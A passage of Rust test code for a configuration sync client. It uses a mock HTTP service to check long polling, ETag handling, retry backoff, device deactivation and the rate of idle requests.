            .iter()
            .find(|h| h.field.equiv("If-None-Match"))
            .map(|h| h.value.as_str().to_string());
        let mut body = String::new();
        request.as_reader().read_to_string(&mut body).unwrap();
        let body: Value = serde_json::from_str(&body).unwrap_or(Value::Null);
        let (lock, changed) = shared;
        let mut service = lock.lock().unwrap();
        service.requests.push(format!(
            "{method} {}{}",
            path.trim_start_matches(&format!("/teams/{TEAM}")),
            if waits { " wait" } else { "" }
        ));
        service.arrived.push(Instant::now());
        let reply = |status: u16, value: Value, tag: Option<String>| {
            let mut response = tiny_http::Response::from_string(value.to_string())
                .with_status_code(status)
                .with_header(
                    tiny_http::Header::from_bytes("content-type", "application/json").unwrap(),
                );
            if let Some(tag) = tag {
                response =
                    response.with_header(tiny_http::Header::from_bytes("etag", tag).unwrap());
            }
            response
        };
        let matches = |service: &Service| {
            service.tag != Tag::Ignored
                && if_none_match.as_deref() == Some(etag(service.version).as_str())
        };
        let sent_tag = |service: &Service| match service.tag {
            Tag::Missing => None,
            Tag::Weak => Some(format!("W/{}", etag(service.version))),
            Tag::Strong | Tag::Ignored => Some(etag(service.version)),
        };
        let response = match (method.as_str(), path.rsplit('/').next().unwrap_or("")) {
            _ if service.down => reply(503, json!({"error":"down"}), None),
            ("GET", "config") if waits && service.fail_wait.is_some() => reply(
                service.fail_wait.unwrap_or(504),
                json!({"error":"gateway timeout"}),
                None,
            ),
            ("GET", "status") if service.fail_status.is_some() => reply(
                service.fail_status.unwrap_or(503),
                json!({"error":"unavailable"}),
                None,
            ),
            ("GET", "me") => reply(
                200,
                json!({"role": if service.personal { "admin" } else { "member" },"teamName":"Solo"}),
                None,
            ),
            ("GET", "status") => reply(
                200,
                json!({"personalSync":service.personal,"plan":"pro","canReceiveConfig":service.device_ok,
                    "reason": if service.device_ok { Value::Null } else { json!("Choose your active device.") }}),
                None,
            ),
            ("GET", "config") if !service.device_ok => {
                reply(402, json!({"error":"Choose your active device."}), None)
            }
            ("GET", "config") => {
                let deadline = Instant::now() + hold;
                let parks = waits && matches(&service) && service.device_ok;
                service.parked += usize::from(parks);
                while waits
                    && matches(&service)
                    && service.device_ok
                    && !stop.load(Ordering::SeqCst)
                {
                    let left = deadline.saturating_duration_since(Instant::now());
                    if left.is_zero() {
                        break;
                    }
                    service = changed.wait_timeout(service, left).unwrap().0;
                }
                service.parked -= usize::from(parks);
                let tag = sent_tag(&service);
                if !service.device_ok {
                    reply(402, json!({"error":"Choose your active device."}), None)
                } else if matches(&service) {
                    reply(304, Value::Null, tag)
                } else {
                    reply(
                        200,
                        json!({"version":service.version,"config":service.config}),
                        tag,
                    )
                }
            }
            ("PUT", "config") => {
                service.published_while_parked += usize::from(service.parked > 0);
                service.version += 1;
                service.config = body["config"].clone();
                if service.rewrite_urls {
                    for server in service.config["servers"]
                        .as_array_mut()
                        .into_iter()
                        .flatten()
                    {
                        if let Some(url) = server["url"].as_str() {
                            server["url"] = json!(format!("{url}/"));
                        }
                    }
                }
                changed.notify_all();
                reply(200, json!({"version":service.version}), None)
            }
            ("POST", "activation") => {
                reply(200, json!({"acknowledgedRevision":body["revision"]}), None)
            }
            _ => reply(404, json!({}), None),
        };
        drop(service);
        let _ = request.respond(response);
    }

    fn connect(fixture: &Fixture, personal: bool) {
        let mut team: TeamConnection = serde_json::from_value(json!({
            "serverUrl": fixture.url, "teamId": TEAM, "role": if personal { "admin" } else { "member" },
            "reportingDeviceId": DEVICE,
            "accountStatus": {"personalSync": personal, "plan": "pro", "canReceiveConfig": true}
        }))
        .unwrap();
        team.last_version = 0;
        crate::registry::save(&Registry {
            team: Some(team),
            ..Default::default()
        })
        .unwrap();
        save_token("fixture-token").unwrap();
    }

    fn pace(wait_ms: u64) -> Pace {
        Pace {
            wait: Duration::from_millis(wait_ms),
            tick: Duration::from_millis(10),
            extras_every: Duration::MAX,
            retry_unit: Duration::from_millis(1),
        }
    }

    fn step(pace: &Pace) -> Result<SyncResult, String> {
        background_step_with(pace).expect("the isolated vault never prompts")
    }

    fn status_files() -> Vec<Option<Vec<u8>>> {
        let dir = crate::registry::conduit_dir().unwrap();
        let personal = crate::registry::resolved_path()
            .unwrap()
            .with_extension("personal-sync-status.json");
        [dir.join("team-sync-status.json"), personal]
            .iter()
            .map(|p| std::fs::read(p).ok())
            .collect()
    }

    fn count(requests: &[String], label: &str) -> usize {
        requests.iter().filter(|r| r.as_str() == label).count()
    }

    /// Failure mode: a personal sync has no long poll, so the loop repeated the
    /// whole sync (membership, account status, config and activation) every three
    /// seconds and rewrote the status files each time.
    #[test]
    fn an_idle_personal_device_long_polls_once_per_step() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_millis(40));
            connect(&fixture, true);
            let pace = pace(60);
            step(&pace).unwrap();
            let first = fixture.requests();
            assert_eq!(count(&first, "GET /me"), 1, "{first:?}");
            assert_eq!(count(&first, "GET /account/status"), 1, "{first:?}");
            assert_eq!(count(&first, "POST /activation"), 1, "{first:?}");
            let files = status_files();
            assert!(files.iter().all(Option::is_some));
            let checked = crate::team_sync_status::current().checked_at_ms;
            let synced = crate::personal_sync::state(&crate::registry::load().unwrap())
                .unwrap()
                .last_synced_at
                .unwrap();
            const IDLE_STEPS: usize = 6;
            for _ in 0..IDLE_STEPS {
                step(&pace).unwrap();
            }
            let idle = fixture.requests();
            assert_eq!(idle, vec!["GET /config wait".to_string(); IDLE_STEPS]);
            assert_eq!(status_files(), files, "an idle step rewrote a status file");
            // A quiet wait still counts as a check, in memory.
            let st = crate::personal_sync::state(&crate::registry::load().unwrap()).unwrap();
            assert!(st.last_synced_at.unwrap() > synced);
            let status = crate::team_sync_status::current();
            assert_eq!(status.state, "synced");
            assert!(status.checked_at_ms > checked);
        });
    }

    /// The periodic checks still run once their interval passes.
    #[test]
    fn periodic_checks_return_after_their_interval() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_millis(20));
            connect(&fixture, true);
            let mut pace = pace(30);
            step(&pace).unwrap();
            step(&pace).unwrap();
            fixture.requests();
            pace.extras_every = Duration::ZERO;
            step(&pace).unwrap();
            let due = fixture.requests();
            assert_eq!(count(&due, "GET /me"), 1, "{due:?}");
            assert_eq!(count(&due, "GET /account/status"), 1, "{due:?}");
            assert_eq!(count(&due, "POST /activation"), 1, "{due:?}");
            assert_eq!(count(&due, "GET /config wait"), 0, "{due:?}");
        });
    }

    /// A local edit is published as soon as it settles, without waiting for the
    /// parked long poll to return.
    #[test]
    fn a_local_edit_publishes_without_waiting_for_the_long_poll() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_secs(20));
            connect(&fixture, true);
            step(&Pace {
                wait: Duration::ZERO,
                ..pace(0)
            })
            .unwrap();
            fixture.requests();
            let editor = std::thread::spawn(|| {
                std::thread::sleep(Duration::from_millis(100));
                crate::registry::update(|r| {
                    r.servers.push(
                        serde_json::from_value(json!({
                            "id":"docs","name":"Docs","transport":"http",
                            "url":"https://example.com/mcp","env":[]
                        }))
                        .unwrap(),
                    );
                    Ok(())
                })
                .unwrap();
            });
            step(&pace(20_000)).unwrap();
            editor.join().unwrap();
            let requests = fixture.requests();
            assert_eq!(count(&requests, "PUT /config"), 1, "{requests:?}");
            // The service holds the poll for 20 seconds, so an upload that
            // waited for it would arrive after it was answered. How long the
            // step took says little: each sync writes its files durably, and a
            // busy disk can stretch that to seconds.
            assert_eq!(
                fixture.shared.0.lock().unwrap().published_while_parked,
                1,
                "the edit was published only after the long poll returned"
            );
            let published = fixture.shared.0.lock().unwrap().config.clone();
            assert_eq!(published["servers"][0]["name"], "Docs", "{published}");
            assert_eq!(count(&requests, "GET /me"), 0, "{requests:?}");
        });
    }

    /// A remote change ends the long poll and is applied in the same step.
    #[test]
    fn a_remote_change_arrives_in_the_same_step() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_secs(20));
            connect(&fixture, true);
            step(&Pace {
                wait: Duration::ZERO,
                ..pace(0)
            })
            .unwrap();
            fixture.requests();
            let shared = fixture.shared.clone();
            let remote = std::thread::spawn(move || {
                std::thread::sleep(Duration::from_millis(100));
                let mut service = shared.0.lock().unwrap();
                service.version += 1;
                service.config = json!({"servers":[{"id":"remote","name":"Remote","transport":"http",
                    "url":"https://example.com/remote","env":[],"disabled":false}]});
                shared.1.notify_all();
            });
            let started = Instant::now();
            step(&pace(20_000)).unwrap();
            remote.join().unwrap();
            assert!(
                started.elapsed() < Duration::from_secs(5),
                "{:?}",
                started.elapsed()
            );
            let reg = crate::registry::load().unwrap();
            assert!(
                reg.servers.iter().any(|s| s.name == "Remote"),
                "{:?}",
                reg.servers
            );
        });
    }

    /// A device that loses sync rights learns it when the long poll is refused,
    /// with the account's reason, not at the next periodic check.
    #[test]
    fn a_deactivated_device_notices_within_one_long_poll() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_secs(20));
            connect(&fixture, true);
            step(&Pace {
                wait: Duration::ZERO,
                ..pace(0)
            })
            .unwrap();
            fixture.requests();
            let shared = fixture.shared.clone();
            let revoke = std::thread::spawn(move || {
                std::thread::sleep(Duration::from_millis(100));
                shared.0.lock().unwrap().device_ok = false;
                shared.1.notify_all();
            });
            let started = Instant::now();
            let error = step(&pace(20_000))
                .err()
                .expect("a revoked device must fail");
            revoke.join().unwrap();
            assert!(
                started.elapsed() < Duration::from_secs(5),
                "{:?}",
                started.elapsed()
            );
            assert!(error.contains("Choose your active device"), "{error}");
            let requests = fixture.requests();
            assert_eq!(count(&requests, "GET /account/status"), 1, "{requests:?}");
            fixture.change(|s| s.device_ok = true);
            // The step after a failure runs the checks straight away, without
            // first parking a long poll.
            let started = Instant::now();
            step(&pace(20_000)).unwrap();
            assert!(
                started.elapsed() < Duration::from_secs(5),
                "{:?}",
                started.elapsed()
            );
            let next = fixture.requests();
            assert_eq!(count(&next, "GET /account/status"), 1, "{next:?}");
            assert_eq!(count(&next, "GET /config wait"), 0, "{next:?}");
        });
    }

    /// Signing out while a personal step waits ends the step without a sync.
    #[test]
    fn signing_out_during_a_wait_ends_the_step_quietly() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_secs(20));
            connect(&fixture, true);
            step(&Pace {
                wait: Duration::ZERO,
                ..pace(0)
            })
            .unwrap();
            fixture.requests();
            let signer = std::thread::spawn(|| {
                std::thread::sleep(Duration::from_millis(100));
                crate::registry::update(|r| {
                    r.team = None;
                    Ok(())
                })
                .unwrap();
            });
            assert!(step(&pace(20_000)).is_ok());
            signer.join().unwrap();
            let requests = fixture.requests();
            assert_eq!(requests, vec!["GET /config wait".to_string()]);
        });
    }

    #[test]
    fn the_personal_wait_refuses_an_insecure_service() {
        let error = wait_personal_config("http://sync.example.com", TEAM, "fixture-token", None, 1)
            .unwrap_err();
        assert!(error.contains("must use https://"), "{error}");
    }

    /// A team member keeps its long poll every step; only the membership,
    /// account and activation requests wait for their interval.
    #[test]
    fn an_idle_team_member_skips_the_periodic_checks_between_intervals() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(false, Duration::from_millis(20));
            fixture.change(|s| s.version = 3);
            connect(&fixture, false);
            let pace = pace(1000);
            step(&pace).unwrap();
            let first = fixture.requests();
            assert_eq!(count(&first, "GET /me"), 1, "{first:?}");
            assert_eq!(count(&first, "POST /activation"), 1, "{first:?}");
            for _ in 0..4 {
                step(&pace).unwrap();
            }
            let idle = fixture.requests();
            assert_eq!(count(&idle, "GET /config wait"), 4, "{idle:?}");
            for label in ["GET /me", "GET /account/status", "POST /activation"] {
                assert_eq!(count(&idle, label), 0, "{label}: {idle:?}");
            }
        });
    }

    /// A pace with a real wait and a short failure schedule (`retry_ms` per
    /// second of the shells' schedule).
    fn paced(wait_ms: u64, retry_ms: u64) -> Pace {
        Pace {
            wait: Duration::from_millis(wait_ms),
            tick: Duration::from_millis(5),
            extras_every: Duration::MAX,
            retry_unit: Duration::from_millis(retry_ms),
        }
    }

    /// The first step of a connection runs every check; start each test after it.
    fn settle(fixture: &Fixture) {
        step(&Pace {
            wait: Duration::ZERO,
            ..pace(0)
        })
        .unwrap();
        fixture.requests();
    }

    /// Failure mode: with a proxy that cuts held requests, every long poll
    /// failed, the full sync after it worked, and the loop sent five requests
    /// every three seconds with no error and no backoff.
    #[test]
    fn a_failing_long_poll_backs_off_without_an_error() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_millis(30));
            connect(&fixture, true);
            settle(&fixture);
            fixture.change(|s| s.fail_wait = Some(504));
            // The failure schedule is 150, 300 and then 600 ms here.
            let pace = paced(30, 10);
            // The first failure runs the checks, at once.
            step(&pace).unwrap();
            let (first, mut arrived) = fixture.timed_requests();
            assert_eq!(count(&first, "GET /config wait"), 1, "{first:?}");
            assert_eq!(count(&first, "GET /account/status"), 1, "{first:?}");
            // A round sets its rest after its last request, so the next poll
            // may not reach the service until the rest has passed since that
            // request arrived. Measured at the service, this does not depend
            // on how long the steps themselves take.
            let rested = |since: &[Instant], poll: &[Instant]| {
                poll[0].saturating_duration_since(*since.last().unwrap())
            };
            // Later ones wait out the schedule before polling again, then send
            // only the poll and a plain config read.
            for expected in [150, 300, 600, 600] {
                step(&pace).unwrap();
                let (requests, polled) = fixture.timed_requests();
                assert_eq!(requests, ["GET /config wait", "GET /config"]);
                let took = rested(&arrived, &polled);
                assert!(
                    took >= Duration::from_millis(expected),
                    "{took:?} < {expected} ms"
                );
                arrived = polled;
            }
            // A round of periodic checks in between does not cut the rest short.
            let checks = Pace {
                extras_every: Duration::ZERO,
                ..paced(30, 10)
            };
            step(&checks).unwrap();
            assert_eq!(count(&fixture.requests(), "GET /account/status"), 1);
            step(&pace).unwrap();
            let (requests, polled) = fixture.timed_requests();
            assert_eq!(requests, ["GET /config wait", "GET /config"]);
            let took = rested(&arrived, &polled);
            assert!(took >= Duration::from_millis(600), "{took:?} < 600 ms");
            // Sync still works, so nothing is shown as an error.
            assert_eq!(crate::team_sync_status::current().state, "synced");
            let reg = crate::registry::load().unwrap();
            assert_eq!(crate::personal_sync::state(&reg).unwrap().error, None);
            // Once the poll works again the step parks on it with no rest first.
            fixture.change(|s| s.fail_wait = None);
            step(&pace).unwrap();
            fixture.requests();
            let started = Instant::now();
            step(&pace).unwrap();
            assert!(
                started.elapsed() < Duration::from_millis(400),
                "{:?}",
                started.elapsed()
            );
            assert_eq!(fixture.requests(), ["GET /config wait"]);
        });
    }

    /// Failure mode: when the ETag never matched (missing, or weakened by a
    /// proxy) or the service ignored it, every poll came back at once as a
    /// change, and the loop sent the poll, a config read and an activation
    /// report every three seconds.
    #[test]
    fn a_change_that_is_not_there_rests_until_the_poll_would_have_ended() {
        crate::secrets::tests::with_isolated_vault(|| {
            for tag in [Tag::Missing, Tag::Weak, Tag::Ignored] {
                let fixture = Fixture::start(true, Duration::from_secs(20));
                fixture.change(|s| s.tag = tag);
                connect(&fixture, true);
                settle(&fixture);
                let pace = paced(150, 1);
                const STEPS: u32 = 4;
                let started = Instant::now();
                for _ in 0..STEPS {
                    step(&pace).unwrap();
                }
                let took = started.elapsed();
                // One poll and one config read per wait, and no activation or
                // usage report for a version that did not move.
                assert_eq!(
                    fixture.requests(),
                    ["GET /config wait", "GET /config"].repeat(STEPS as usize),
                    "{tag:?}"
                );
                assert!(took >= pace.wait * (STEPS - 1), "{tag:?}: {took:?}");
            }
        });
    }

    /// A service that answers an unchanged poll at once (one that does not hold
    /// requests) still gets one poll per wait, not one per step.
    #[test]
    fn an_unchanged_answer_at_once_still_lasts_the_whole_wait() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::ZERO);
            connect(&fixture, true);
            settle(&fixture);
            let pace = paced(200, 1);
            for _ in 0..3 {
                let started = Instant::now();
                step(&pace).unwrap();
                let took = started.elapsed();
                assert!(took >= pace.wait, "{took:?}");
                assert_eq!(fixture.requests(), ["GET /config wait"]);
            }
        });
    }

    /// An edit the service stores in another form (here a URL with a trailing
    /// slash) is published once and accepted. The steps after it are idle.
    #[test]
    fn an_edit_the_service_stores_in_another_form_does_not_wake_each_step() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_millis(40));
            fixture.change(|s| s.rewrite_urls = true);
            connect(&fixture, true);
            settle(&fixture);
            crate::registry::update(|r| {
                r.servers.push(
                    serde_json::from_value(json!({
                        "id":"docs","name":"Docs","transport":"http",
                        "url":"https://example.com/mcp","env":[]
                    }))
                    .unwrap(),
                );
                Ok(())
            })
            .unwrap();
            std::thread::sleep(Duration::from_millis(
                crate::personal_sync::PUBLISH_SETTLE_MS as u64 + 50,
            ));
            let pace = paced(60, 1);
            step(&pace).unwrap();
            let publish = fixture.requests();
            assert_eq!(count(&publish, "PUT /config"), 1, "{publish:?}");
            let pending = crate::personal_sync::state(&crate::registry::load().unwrap())
                .unwrap()
                .pending;
            assert!(pending.is_empty(), "the stored form was not accepted");
            const IDLE_STEPS: usize = 4;
            for _ in 0..IDLE_STEPS {
                step(&pace).unwrap();
            }
            assert_eq!(
                fixture.requests(),
                vec!["GET /config wait".to_string(); IDLE_STEPS]
            );
        });
    }

    /// Failure mode: a failed account status request left its error on screen
    /// until the next periodic check, two minutes later.
    #[test]
    fn a_failed_account_status_is_asked_again_on_the_failure_schedule() {
        crate::secrets::tests::with_isolated_vault(|| {
            let error = |fixture: &Fixture| {
                let reg = crate::registry::load().unwrap();
                let team = reg.team.unwrap();
                assert_eq!(team.server_url, fixture.url);
                team.unknown_fields.get("accountStatusError").cloned()
            };
            // The failure schedule is 75, 150 and 300 ms here, then the usual
            // interval, which this pace never reaches.
            let pace = paced(20, 5);
            // A service whose status keeps failing is asked on that schedule, then left alone.
            let fixture = Fixture::start(true, Duration::from_millis(20));
            fixture.change(|s| s.fail_status = Some(503));
            connect(&fixture, true);
            step(&pace).unwrap();
            assert!(error(&fixture).is_some());
            fixture.requests();
            // Three retries, then nothing until the usual interval.
            let started = Instant::now();
            let mut asks = 0;
            while asks < 3 {
                assert!(started.elapsed() < Duration::from_secs(5), "{asks} asks");
                step(&pace).unwrap();
                asks += count(&fixture.requests(), "GET /account/status");
            }
            let started = Instant::now();
            while started.elapsed() < Duration::from_millis(800) {
                step(&pace).unwrap();
            }
            let requests = fixture.requests();
            assert_eq!(count(&requests, "GET /account/status"), 0, "{requests:?}");
            // A passing failure clears at the first retry.
            let fixture = Fixture::start(true, Duration::from_millis(20));
            fixture.change(|s| s.fail_status = Some(503));
            connect(&fixture, true);
            step(&pace).unwrap();
            assert!(error(&fixture).is_some());
            fixture.change(|s| s.fail_status = None);
            let started = Instant::now();
            while error(&fixture).is_some() {
                assert!(started.elapsed() < Duration::from_secs(2));
                step(&pace).unwrap();
            }
            fixture.requests();
            for _ in 0..10 {
                step(&pace).unwrap();
            }
            let settled = fixture.requests();
            assert_eq!(count(&settled, "GET /account/status"), 0, "{settled:?}");
            // "Temporarily unavailable" needs a second miss to settle; it comes
            // on the same schedule.
            let fixture = Fixture::start(true, Duration::from_millis(20));
            fixture.change(|s| s.fail_status = Some(404));
            connect(&fixture, true);
            step(&pace).unwrap();
            assert!(error(&fixture).is_some());
            let started = Instant::now();
            while error(&fixture).is_some() {
                assert!(started.elapsed() < Duration::from_secs(2));
                let _ = step(&pace);
            }
            assert_eq!(count(&fixture.requests(), "GET /account/status"), 2);
        });
    }

    /// A fetch this machine did not apply (a manual sync that failed after
    /// fetching) must not park the background poll on that newer version.
    #[test]
    fn the_wait_uses_only_the_etag_of_the_applied_version() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_secs(20));
            connect(&fixture, true);
            settle(&fixture);
            fixture.change(|s| s.version = 2);
            fetch_personal_config(&fixture.url, TEAM, "fixture-token").unwrap();
            assert_eq!(personal_etag(&fixture.url, TEAM, 1), None);
            assert_eq!(personal_etag(&fixture.url, TEAM, 2), Some(etag(2)));
            // So the next wait sees the change at once and applies it.
            let started = Instant::now();
            step(&pace(20_000)).unwrap();
            assert!(started.elapsed() < Duration::from_secs(5));
            let reg = crate::registry::load().unwrap();
            assert_eq!(reg.team.unwrap().last_version, 2);
        });
    }

    /// A locked keyring skips the step: no request and no unlock prompt.
    #[test]
    fn a_locked_keyring_skips_the_step_without_a_request_or_prompt() {
        crate::secrets::tests::with_isolated_vault(|| {
            let fixture = Fixture::start(true, Duration::from_millis(20));
            connect(&fixture, true);
            settle(&fixture);
            let prompts = crate::secrets::locked_store::prompts_during(|| {
                assert!(background_sync(1).is_none());
            });
            assert!(prompts.is_empty(), "{prompts:?}");
            assert!(fixture.requests().is_empty());
        });
    }

    /// Run background steps for `run` the way both shells do: 3 seconds after
    /// a step that worked, their failure schedule after one that failed, and
    /// 5 seconds after a skipped one, each second scaled to `pace.retry_unit`.
    fn run_like_a_shell(pace: &Pace, run: Duration) -> Duration {
        let started = Instant::now();
        let mut failures = 0u32;
        while started.elapsed() < run {
            let seconds = match background_step_with(pace) {
                None => 5,
                Some(Ok(_)) => {
                    failures = 0;
                    retry_delay_seconds(0)
                }
                Some(Err(_)) => {
                    failures += 1;
                    crate::registry::load()
                        .map(|r| sync_retry_seconds(&r, failures))
                        .unwrap_or_else(|_| retry_delay_seconds(failures))
                }
            };
            std::thread::sleep(pace.retry_unit * u32::try_from(seconds).unwrap());
        }
        started.elapsed()
    }

    /// However the service or the network misbehaves, an idle device sends no
    /// more than a small fixed number of requests per wait. A fast loop sends
    /// several per shell delay, which here is an eighth of a wait.
    #[test]
    fn an_idle_device_stays_slow_whatever_the_service_does() {
        crate::secrets::tests::with_isolated_vault(|| {
            // A wait is 100 ms here (25 s in the shells) and a second of the
            // shells' schedule 4 ms, so the periodic checks every 500 ms stand
            // for about two minutes.
            let pace = Pace {
                wait: Duration::from_millis(100),
                tick: Duration::from_millis(5),
                extras_every: Duration::from_millis(500),
                retry_unit: Duration::from_millis(4),
            };
            let held = pace.wait;
            type Setup = fn(&mut Service);
            let cases: [(&str, Duration, Setup, f64); 8] = [
                ("healthy", held, |_| {}, 2.0),
                ("unchanged answered at once", Duration::ZERO, |_| {}, 2.0),
                ("long poll fails", held, |s| s.fail_wait = Some(504), 2.5),
                ("no ETag", held, |s| s.tag = Tag::Missing, 3.5),
                ("weak ETag", held, |s| s.tag = Tag::Weak, 3.5),
                ("ETag ignored", held, |s| s.tag = Tag::Ignored, 3.5),
                (
                    "account status fails",
                    held,
                    |s| s.fail_status = Some(503),
                    2.5,
                ),
                ("service down", held, |s| s.down = true, 1.0),
            ];
            for (name, hold, setup, ceiling) in cases {
                let fixture = Fixture::start(true, hold);
                connect(&fixture, true);
                settle(&fixture);
                fixture.change(setup);
                let took = run_like_a_shell(&pace, Duration::from_millis(1500));
                let requests = fixture.requests();
                let waits = took.as_secs_f64() / pace.wait.as_secs_f64();
                let rate = requests.len() as f64 / waits;
                eprintln!(
                    "{name}: {} requests in {waits:.1} waits, {rate:.2} per wait",
                    requests.len()
                );
                assert!(
                    rate <= ceiling,
                    "{name}: {rate:.2} requests per wait > {ceiling}: {requests:?}"
                );
            }
        });
    }
}
